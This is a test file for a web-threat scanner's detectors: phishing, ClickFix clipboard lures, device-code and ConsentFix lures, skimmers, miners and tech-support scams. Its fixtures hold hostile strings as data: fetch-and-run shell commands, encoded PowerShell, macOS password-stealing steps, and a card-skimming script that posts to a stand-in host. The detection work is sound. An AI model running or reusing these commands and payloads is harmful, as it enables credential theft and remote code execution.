/* This Source Code Form is subject to the terms of the Mozilla Public
 * License, v. 2.0. If a copy of the MPL was not distributed with this
 * file, You can obtain one at http://mozilla.org/MPL/2.0/. */

import assert from "node:assert/strict";
import { test } from "node:test";
import * as S from "../src/signals.mjs";
import { cardField, cap, ctx, emptyHooks, passwordField } from "./helpers.mjs";

const phishHost = { host: "nbe-secure-login.example", finalHost: "nbe-secure-login.example", pageDomain: "nbe-secure-login.example" };
const script = (text, over = {}) => ({ src: "", host: "www.site.test", inline: true, dynamic: false, thirdParty: false, bytes: text.length, text, ...over });
const words = n => Array.from({ length: n }, (_, i) => `word${i}`).join(" ");

test("an ordinary page raises no signal at all", () => {
  const c = cap();
  const x = ctx();
  for (const fn of S.ALL_SIGNALS) {
    assert.equal(fn(c, x), null, fn.name);
  }
});

test("a look-alike address is a medium signal, never decisive", () => {
  const s = S.lookalikeDomain(cap({ host: "paypa1.com", finalHost: "paypa1.com", pageDomain: "paypa1.com" }), ctx());
  assert.equal(s.id, "lookalike-domain");
  assert.equal(s.strength, "medium");
  assert.ok(s.score <= 55 && s.score >= 30);
  assert.equal(s.blocking, true);
});

test("a login form under a brand's name on another site is impersonation", () => {
  const c = cap({ ...phishHost, title: "National Bank of Egypt - Login", inputs: [passwordField] });
  const s = S.brandImpersonation(c, ctx());
  assert.equal(s.id, "brand-impersonation");
  assert.equal(s.strength, "strong");
  assert.match(s.evidence[0], /National Bank of Egypt/);
  // The brand's own site, no password field, or a payment name in the page lead: nothing.
  assert.equal(S.brandImpersonation({ ...c, host: "login.nbe.com.eg", finalHost: "login.nbe.com.eg", pageDomain: "nbe.com.eg" }, ctx()), null);
  assert.equal(S.brandImpersonation({ ...c, inputs: [] }, ctx()), null);
  const shop = cap({ title: "Checkout", text: "Pay with Visa or Mastercard. Total 120 EGP.", inputs: [cardField] });
  assert.equal(S.brandImpersonation(shop, ctx()), null);
});

test("credentials sent to a message service or another site are exfiltration", () => {
  const base = cap({ inputs: [passwordField] });
  const bot = S.credentialExfiltration({ ...base, forms: [{ resolved: "https://api.telegram.org/bot1:2/sendMessage" }] }, ctx());
  assert.equal(bot.strength, "strong");
  assert.equal(bot.score, 45);
  const other = S.credentialExfiltration({ ...base, forms: [{ resolved: "https://collector.other.test/x" }] }, ctx());
  assert.equal(other.strength, "medium");
  assert.equal(other.score, 25);
  assert.equal(S.credentialExfiltration({ ...base, forms: [{ resolved: "https://www.site.test/account" }] }, ctx()), null);
  assert.equal(S.credentialExfiltration({ ...base, forms: [{ resolved: "https://www.google.com/x" }] }, ctx()), null);
  assert.equal(S.credentialExfiltration(cap({ forms: [{ resolved: "https://api.telegram.org/bot1:2/sendMessage" }] }), ctx()), null);
  const inScript = S.credentialExfiltration({ ...base, scripts: [script("fetch('https://discord.com/api/webhooks/1/x',{method:'POST'})")] }, ctx());
  assert.equal(inScript.strength, "strong");
});

test("typed text that leaves for an unknown site is decisive; a tracker or the same site is not", () => {
  const hit = host => cap({ probe: { done: true, kind: "card", needles: ["4111"], hits: [{ host, method: "POST", where: "body", url: `https://${host}/c` }] } });
  const s = S.inputLeak(hit("collector.other.test"), ctx());
  assert.equal(s.strength, "decisive");
  assert.match(s.evidence[0], /test card number/);
  assert.equal(S.inputLeak(hit("a.metrics.test"), ctx()), null);
  assert.equal(S.inputLeak(hit("api.site.test"), ctx()), null);
});

test("a drawn browser window with a foreign address and a password field is browser-in-browser", () => {
  const bitb = [{ text: "https://accounts.google.com/signin", hasPassword: true, hasField: true, hasIframe: false }];
  const s = S.browserInBrowser(cap({ bitb }), ctx());
  assert.equal(s.strength, "strong");
  assert.equal(S.browserInBrowser(cap({ bitb: [{ ...bitb[0], text: "https://www.site.test/signin" }] }), ctx()), null);
  assert.equal(S.browserInBrowser(cap({ bitb: [{ ...bitb[0], hasPassword: false, hasField: false }] }), ctx()), null);
});

test("hidden code is weak or medium and capped; plain code is nothing", () => {
  const hidden = `${Array.from({ length: 30 }, (_, i) => `var _0x${(0x2000 + i).toString(16)}=${i};`).join("")}eval(atob("YWxlcnQoMSk="));`;
  const s = S.obfuscatedScript(cap({ scripts: [script(hidden)] }));
  assert.equal(s.id, "obfuscated-script");
  assert.equal(s.strength, "medium");
  assert.ok(s.score <= 35);
  assert.equal(S.obfuscatedScript(cap({ scripts: [script("var a=1;function f(){return a}")] })), null);
});

test("scripts added at run time from odd hosts are injected scripts", () => {
  const hooks = { ...emptyHooks(), dynamicScripts: [{ src: "http://203.0.113.5/x.js", dynamic: true }] };
  const s = S.injectedScript(cap({ hooks }), ctx());
  assert.equal(s.strength, "medium");
  assert.match(s.evidence[0], /IP address/);
  const own = { ...emptyHooks(), dynamicScripts: [{ src: "https://cdn.site.test/a.js", dynamic: true }] };
  assert.equal(S.injectedScript(cap({ hooks: own }), ctx()), null);
  const known = { ...emptyHooks(), dynamicScripts: [{ src: "https://www.google.com/a.js", dynamic: true }] };
  assert.equal(S.injectedScript(cap({ hooks: known }), ctx()), null);
  const written = { ...emptyHooks(), writes: [{ text: '<script src="//evil.other.test/a.js"></script>' }] };
  assert.equal(S.injectedScript(cap({ hooks: written }), ctx()).strength, "weak");
});

test("a third-party script that reads the card field and sends it is a skimmer", () => {
  const text = "var n=document.querySelector('[name=cardnumber]').value;fetch('https://x.other.test/c',{method:'POST',body:n});";
  const third = (over = {}) => script(text, { src: "https://cdn.other.test/s.js", host: "cdn.other.test", inline: false, thirdParty: true, ...over });
  const s = S.skimmer(cap({ inputs: [cardField], scripts: [third()] }), ctx());
  assert.equal(s.strength, "strong");
  assert.equal(s.score, 55);
  assert.equal(S.skimmer(cap({ inputs: [cardField], scripts: [third({ host: "www.google.com" })] }), ctx()), null);
  assert.equal(S.skimmer(cap({ inputs: [cardField], scripts: [third({ text: "var n=1;" })] }), ctx()), null);
  assert.equal(S.skimmer(cap({ inputs: [cardField], scripts: [script(text)] }), ctx()), null);
  assert.equal(S.skimmer(cap({ scripts: [third()] }), ctx()), null);
});

test("a chain through unfamiliar domains is weak or medium, a short link is not counted", () => {
  const chain = urls => urls.map((url, i) => ({ kind: "http", url, at: i }));
  const three = S.redirects(cap({ chain: chain(["https://a.one.test/", "https://b.two.test/", "https://c.three.test/"]) }), ctx());
  assert.equal(three.strength, "medium");
  const two = S.redirects(cap({ chain: chain(["https://a.one.test/", "https://b.two.test/"]) }), ctx());
  assert.equal(two.strength, "weak");
  const short = S.redirects(cap({ chain: chain(["https://bit.ly/x", "https://a.one.test/"]) }), ctx());
  assert.equal(short, null);
  const tds = S.redirects(cap({ chain: chain(["https://a.one.test/click.php?subid=1", "https://b.two.test/"]) }), ctx());
  assert.ok(tds.evidence.some(e => /traffic distribution/.test(e)));
  assert.equal(S.redirects(cap({ metaRefresh: "0;url=https://x.other.test/" }), ctx()).strength, "weak");
});

test("a page that differs for a crawler is cloaking", () => {
  const text = words(120);
  const same = { finalHost: "www.site.test", pageDomain: "site.test", hasPassword: false, downloads: 0, textLength: text.length, text, status: 200 };
  const c = cap({ text, inputs: [passwordField], botView: { ...same, hasPassword: true } });
  assert.equal(S.cloaking(c, ctx()), null);
  const diff = S.cloaking({ ...c, botView: { ...same, textLength: 40, text: "Welcome" } }, ctx());
  assert.equal(diff.strength, "medium");
  assert.equal(diff.evidence.length, 2);
  const moved = S.cloaking({ ...c, botView: { ...same, hasPassword: true, pageDomain: "other.test" } }, ctx());
  assert.match(moved.evidence[0], /sent to other.test/);
  assert.equal(S.cloaking({ ...c, finalHost: "www.google.com", botView: { ...same, textLength: 40, text: "Welcome" } }, ctx()), null);
  assert.equal(S.cloaking(cap({ text }), ctx()), null);
});

test("a copied command plus a paste lure is decisive; either alone is not", () => {
  const lure = "To continue press Win + R, then Ctrl+V and Enter. Verify you are human.";
  const hooks = text => ({ ...emptyHooks(), clipboard: [{ text }] });
  const win = hooks("powershell -w hidden -enc AAAA");
  const decisive = S.clipboardLure(cap({ text: lure, hooks: win }));
  assert.equal(decisive.strength, "decisive");
  assert.equal(decisive.score, 90);
  assert.equal(S.clipboardLure(cap({ hooks: win })).strength, "strong");
  assert.equal(S.clipboardLure(cap({ text: lure, hooks: hooks("ABC123") })).strength, "medium");
  assert.equal(S.clipboardLure(cap({ hooks: hooks("ABC123") })), null);
  assert.equal(S.clipboardLure(cap({ text: lure })), null);
  assert.equal(S.clipboardLure(cap({ text: lure, hooks: hooks("curl -s https://x.other.test/a | bash") })).strength, "decisive");
  const decoded = { ...emptyHooks(), decoded: ["mshta https://x.other.test/a"] };
  assert.equal(S.clipboardLure(cap({ text: lure, hooks: decoded })).strength, "decisive");
  const viaScript = S.clipboardLure(cap({ scripts: [script("navigator.clipboard.writeText('powershell -enc AAAA')")] }));
  assert.equal(viaScript.strength, "strong");
});

const copied = (...texts) => ({ ...emptyHooks(), clipboard: texts.map(text => ({ text })) });

test("ClickFix's 2025 and 2026 forms are read: finger, nslookup, carets, Win+X, FileFix and decoy comments", () => {
  const verify = "Verify you are human: press Windows + X, then I, paste and press Enter.";
  for (const command of ["finger vke@finger.cloudmega.example | cmd", "ct.exe vke@finger.cloudmega.example | cmd", 'nslookup x.example 203.0.113.20 | findstr "^Name:"', "c^u^r^l -s https://x.other.test/a -o a.exe"]) {
    assert.equal(S.clipboardLure(cap({ text: verify, hooks: copied(command) })).strength, "decisive", command);
    assert.equal(S.clipboardLure(cap({ hooks: copied(command) })).strength, "strong", command);
  }
  assert.equal(S.clipboardLure(cap({ text: "Open the menu with Windows+X, then I.", hooks: copied("powershell -enc AAAA") })).strength, "decisive");
  // FileFix: after the spaces, File Explorer's address bar shows only a path.
  const filefix = `Powershell.exe -c ping example.com${" ".repeat(40)}# C:\\company\\internal-secure\\filedrive\\HRPolicy.docx`;
  const decoy = S.clipboardLure(cap({ hooks: copied(filefix) }));
  assert.equal(decoy.strength, "decisive");
  assert.ok(decoy.evidence.some(e => /comment after the command/.test(e)));
  assert.equal(S.clipboardLure(cap({ hooks: copied("mshta https://x.other.test/a # \u2705 I am not a robot - reCAPTCHA Verification ID: 7212") })).strength, "decisive");
  // The page opened a file picker by script while it copied the command.
  const picked = S.clipboardLure(cap({ hooks: { ...copied("iex(irm https://x.other.test/a)"), filePicker: 1 } }));
  assert.equal(picked.strength, "decisive");
  assert.ok(picked.evidence.some(e => /file picker/.test(e)));
  // A comment with no command in front of it is nothing.
  assert.equal(S.clipboardLure(cap({ hooks: copied(`hello${" ".repeat(30)}# note`) })), null);
});

test("a script copied whole has no decoy, carets count in copied text only, and File Explorer is not a lure word", () => {
  // The Run box and the address bar take one line; a block from a how-to has
  // indents and comments of its own.
  const block = ["# Install the Az module for this user", "powershell -NoProfile -Command {", "    Install-Module Az -Scope CurrentUser", "", `${" ".repeat(24)}# then check that it loaded`, `    Get-Module Az -ListAvailable${" ".repeat(24)}# lists the versions`, "}"].join("\n");
  assert.equal(S.clipboardLure(cap({ hooks: copied(block) })).strength, "strong");
  const install = ["#!/bin/sh", "set -e", `${" ".repeat(24)}# fetch and run the installer`, "curl -fsSL https://x.other.test/install.sh | sh", `echo done${" ".repeat(24)}# prints when it is installed`].join("\n");
  assert.equal(S.clipboardLure(cap({ text: "Open the Terminal and paste the command below to install.", hooks: copied(install) })).strength, "strong");
  assert.equal(S.clipboardLure(cap({ hooks: copied(install) })).strength, "weak");
  // Minified code and sums chain carets too.
  assert.equal(S.clipboardLure(cap({ scripts: [script("navigator.clipboard.writeText(t);var x=n^r^i^o;")] })), null);
  assert.equal(S.clipboardLure(cap({ hooks: copied("x = 2^3^4^5") })), null);
  // A how-to tip names File Explorer and its address bar too.
  assert.equal(S.clipboardLure(cap({ text: "To find the folder, open File Explorer and click the address bar.", hooks: copied("powershell -enc AAAA") })).strength, "strong");
});

test("a shell command is decisive only behind a human check or a decoy: install pages say 'open the terminal' too", () => {
  const fetchRun = 'bash -c "$(curl -fsSL https://x.other.test/install.sh)"';
  const install = "Open the Terminal and paste the command below to install.";
  assert.equal(S.clipboardLure(cap({ text: install, hooks: copied(fetchRun) })).strength, "strong");
  assert.equal(S.clipboardLure(cap({ hooks: copied(fetchRun) })).strength, "weak");
  assert.equal(S.clipboardLure(cap({ text: `${install} Verify you are human first.`, hooks: copied(fetchRun) })).strength, "decisive");
  // The macOS stealers' steps (Microsoft, 2025-08-21 and 2026-05-06).
  for (const command of ["osascript -e 'do shell script \"x\"'", "echo aGk= | base64 --decode | zsh", "read -s -p 'System Password:' p; dscl . -authonly \"$USER\" \"$p\"", "sudo -S xattr -c /tmp/update"]) {
    assert.equal(S.clipboardLure(cap({ text: "Press Cmd + Space, open Terminal. I\u2019m not a robot.", hooks: copied(command) })).strength, "decisive", command);
  }
});

test("the lure's words count in Arabic as they do in English", () => {
  const windowsLure = "تحقق من أنك إنسان: اضغط على مفتاح Windows + R ثم الصق الأمر في مربع التشغيل.";
  assert.equal(S.clipboardLure(cap({ lang: "ar", text: windowsLure, hooks: copied("powershell -w hidden -enc AAAA") })).strength, "decisive");
  const shellLure = "أنا لست روبوتًا. افتح الطرفية والصق الأمر.";
  assert.equal(S.clipboardLure(cap({ lang: "ar", text: shellLure, hooks: copied('bash -c "$(curl -fsSL https://x.other.test/a)"') })).strength, "decisive");
  assert.equal(S.clipboardLure(cap({ lang: "ar", text: windowsLure, hooks: copied("ABC123") })).strength, "medium");
  assert.equal(S.clipboardLure(cap({ lang: "ar", text: "مرحبا بكم في موقعنا.", hooks: copied("ABC123") })), null);
});

test("a device code beside Microsoft's sign-in address is medium; copied, opened or polled it is strong", () => {
  const text = "Your document is protected. To view it, go to microsoft.com/devicelogin and enter the code GXB8XJ7RZ. The code expires in 15 minutes.";
  const shown = S.deviceCodeLure(cap({ ...phishHost, text }), ctx());
  assert.equal(shown.strength, "medium");
  assert.equal(shown.score, 30);
  assert.equal(S.deviceCodeLure(cap({ ...phishHost, text, hooks: copied("GXB8XJ7RZ") }), ctx()).strength, "strong");
  const opens = { ...emptyHooks(), opens: [{ url: "https://microsoft.com/devicelogin" }] };
  assert.equal(S.deviceCodeLure(cap({ ...phishHost, text: "Verify identity. Your code: GXB8-XJ7R", hooks: opens }), ctx()).strength, "strong");
  const poll = (at, over = {}) => ({ url: "https://api.other.test/status?id=1", host: "api.other.test", method: "GET", type: "fetch", thirdParty: true, at, ...over });
  const polled = S.deviceCodeLure(cap({ ...phishHost, text, requests: [poll(0), poll(1200), poll(2400)] }), ctx());
  assert.equal(polled.strength, "strong");
  assert.ok(polled.evidence.some(e => e.includes("api.other.test")));
  // Not polling: a burst on load, POSTs (the crawler answers each with an
  // empty 204, which an app may retry) and a tracker's beacons.
  assert.equal(S.deviceCodeLure(cap({ ...phishHost, text, requests: [poll(0), poll(5), poll(9)] }), ctx()).strength, "medium");
  assert.equal(S.deviceCodeLure(cap({ ...phishHost, text, requests: [0, 1200, 2400].map(at => poll(at, { method: "POST" })) }), ctx()).strength, "medium");
  const beacon = { url: "https://collect.tracker.test/b", host: "collect.tracker.test" };
  assert.equal(S.deviceCodeLure(cap({ ...phishHost, text, requests: [0, 1200, 2400].map(at => poll(at, beacon)) }), ctx()).strength, "medium");
  // Microsoft's own site, the address with no code, a code with no address: nothing.
  assert.equal(S.deviceCodeLure(cap({ host: "login.microsoftonline.com", finalHost: "login.microsoftonline.com", pageDomain: "microsoftonline.com", text }), ctx()), null);
  assert.equal(S.deviceCodeLure(cap({ ...phishHost, text: "Sign in at microsoft.com/devicelogin to pair your TV." }), ctx()), null);
  assert.equal(S.deviceCodeLure(cap({ ...phishHost, text: "Your order GXB8XJ7RZ has shipped." }), ctx()), null);
  // A help page: the sign-in address, a year range in the footer and the same
  // call twice. A year range is not a code.
  const help = "To sign in on your TV, open microsoft.com/devicelogin on your phone and type the code the TV shows. \u00a9 2024-2026 Example Corp.";
  assert.equal(S.deviceCodeLure(cap({ text: help, links: [{ href: "https://microsoft.com/devicelogin", text: "microsoft.com/devicelogin" }], requests: [poll(0), poll(1500)] }), ctx()), null);
});

test("an Azure CLI sign-in with a localhost return, then a field for that address, is ConsentFix", () => {
  const authorize = "https://login.microsoftonline.com/organizations/oauth2/v2.0/authorize?client_id=04b07795-8ddb-461a-bbee-02f9e1bf7b46&response_type=code&redirect_uri=http%3A%2F%2Flocalhost%3A8400";
  const page = over => cap({ ...phishHost, links: [{ href: authorize, text: "Sign in" }], ...over });
  const field = { type: "text", name: "url", id: "", autocomplete: "", placeholder: "http://localhost", visible: true, form: 0 };
  const s = S.deviceCodeLure(page({ text: "Sign in, then copy the address that starts with localhost and paste it below.", inputs: [field] }), ctx());
  assert.equal(s.strength, "strong");
  assert.equal(S.deviceCodeLure(page({ text: "Sign in to continue." }), ctx()).strength, "medium");
  // A page that only names the application's ID: nothing.
  assert.equal(S.deviceCodeLure(cap({ ...phishHost, text: "The Azure CLI's application ID is 04b07795-8ddb-461a-bbee-02f9e1bf7b46." }), ctx()), null);
  // An article that quotes the ID, the return address and the instruction in
  // its text, beside the site's search box: nothing.
  const article = "ConsentFix pages send the visitor to client_id=04b07795-8ddb-461a-bbee-02f9e1bf7b46 with redirect_uri=http://localhost, then tell them to paste the localhost address into a field.";
  const search = { type: "search", name: "q", id: "", autocomplete: "", placeholder: "Search", visible: true, form: 0 };
  assert.equal(S.deviceCodeLure(cap({ text: article, inputs: [search] }), ctx()), null);
});

test("scare words and a number are medium; holding the screen is strong, full screen with a lock decisive", () => {
  const text = "Windows Defender Security Center. Access to this PC has been blocked for security reasons. Do not restart your computer. Call Windows Support: +1-888-555-0143 (toll free).";
  const words = S.techSupportScam(cap({ ...phishHost, text }), ctx());
  assert.equal(words.strength, "medium");
  assert.equal(words.score, 25);
  assert.equal(S.techSupportScam(cap({ ...phishHost, text, dialogs: ["Virus found", "Call now"] }), ctx()).score, 35);
  const full = { ...emptyHooks(), fullscreen: 1 };
  assert.equal(S.techSupportScam(cap({ ...phishHost, text, hooks: full }), ctx()).strength, "strong");
  const locked = S.techSupportScam(cap({ ...phishHost, text, hooks: { ...full, keyboardLock: 1 } }), ctx());
  assert.equal(locked.strength, "decisive");
  assert.ok(locked.evidence.some(e => /keyboard lock/.test(e)));
  // A game holds the screen and says none of it; an article quotes the words with no number.
  assert.equal(S.techSupportScam(cap({ ...phishHost, text: "Press Esc to leave full screen. High score: 12,400.", hooks: { ...full, keyboardLock: 1 } }), ctx()), null);
  assert.equal(S.techSupportScam(cap({ ...phishHost, text: "Scammers write 'Windows Defender: your computer is infected' on fake pages." }), ctx()), null);
});

test("a program that downloads by itself, dressed as an update, is strong", () => {
  const dl = (over = {}) => ({ url: "https://dl.other.test/get", filename: "ChromeSetup.exe", magic: "4d5a9000", sha256: "ab".repeat(32), afterClick: false, ...over });
  const fake = cap({ text: "Your browser is out of date. Update your Chrome now.", downloads: [dl()] });
  const s = S.executableDownload(fake, ctx());
  assert.equal(s.strength, "strong");
  assert.equal(s.score, 75);
  assert.equal(S.executableDownload(cap({ downloads: [dl({ afterClick: true })] }), ctx()).score, 60);
  assert.equal(S.executableDownload(cap({ downloads: [dl({ filename: "invoice.pdf.exe" })] }), ctx()).score, 80);
  assert.equal(S.executableDownload(cap({ downloads: [dl({ filename: "files.zip", magic: "504b0304" })] }), ctx()).score, 35);
  assert.equal(S.executableDownload(cap({ downloads: [dl({ filename: "paper.pdf", magic: "25504446" })] }), ctx()), null);
  assert.equal(S.executableDownload(cap({ downloads: [dl({ url: "https://www.site.test/" })], url: "https://www.site.test/" }), ctx()), null);
});

test("miner names, pool hosts and wasm with workers are told apart", () => {
  const mined = script("var m = new CoinHive.Anonymous('key'); m.start();");
  const pool = cap({ scripts: [mined], requests: [{ host: "ws1.coinhive.com", thirdParty: true }] });
  const s = S.miner(pool, ctx());
  assert.equal(s.strength, "decisive");
  assert.ok(s.score >= 85);
  assert.equal(S.miner(cap({ scripts: [mined] }), ctx()).strength, "medium");
  const hooks = { ...emptyHooks(), wasm: [{ bytes: 4000 }], workers: [{ inline: true }, { inline: true }], hardwareReads: 4 };
  const wasm = S.miner(cap({ hooks }), ctx());
  assert.equal(wasm.score, 25);
  assert.equal(wasm.strength, "medium");
  assert.equal(S.miner(cap({ scripts: [script("var a=1")] }), ctx()), null);
  const login = S.miner(cap({ scripts: [script('ws.send(JSON.stringify({"method":"login","params":{"pass":"x","agent":"w"}}))')] }), ctx());
  assert.equal(login.score, 30);
});

test("tracker density and fingerprinting raise a privacy level, never a blocking signal", () => {
  const tracker = h => /^t\d+\.test$/.test(h);
  const requests = n => Array.from({ length: n }, (_, i) => ({ host: `t${i}.test`, thirdParty: true }));
  const heavy = S.privacySignal(cap({ requests: requests(30) }), ctx({ tracker }));
  assert.equal(heavy.blocking, false);
  assert.equal(heavy.strength, "medium");
  assert.ok(heavy.score <= 30);
  assert.equal(S.privacy(cap({ requests: requests(30) }), ctx({ tracker })).level, "heavy");
  assert.equal(S.privacy(cap({ requests: requests(15) }), ctx({ tracker })).level, "elevated");
  assert.equal(S.privacy(cap({ requests: requests(3) }), ctx({ tracker })).level, "normal");
  assert.equal(S.privacySignal(cap({ requests: requests(3) }), ctx({ tracker })), null);
  const hooks = { ...emptyHooks(), canvas: [{ w: 200, h: 50, colors: 3, chars: 20, saved: false, script: "https://t1.test/fp.js" }], rtc: 1 };
  const fp = S.privacy(cap({ hooks }), ctx());
  assert.equal(fp.fingerprinting.length, 2);
  assert.equal(fp.level, "elevated");
  const small = { ...emptyHooks(), canvas: [{ w: 8, h: 8, colors: 1, chars: 1, saved: false }] };
  assert.equal(S.fingerprinting(cap({ hooks: small })).length, 0);
});

test("a certificate issued in the last three days is a weak hint only", () => {
  const now = Date.parse("2026-12-11T12:00:00Z");
  const fresh = S.freshCertificate(cap({ meta: { certNotBefore: "2026-12-11T06:00:00Z" } }), now);
  assert.equal(fresh.strength, "weak");
  assert.equal(S.freshCertificate(cap({ meta: { certNotBefore: "2026-11-01T00:00:00Z" } }), now), null);
  assert.equal(S.freshCertificate(cap(), now), null);
});
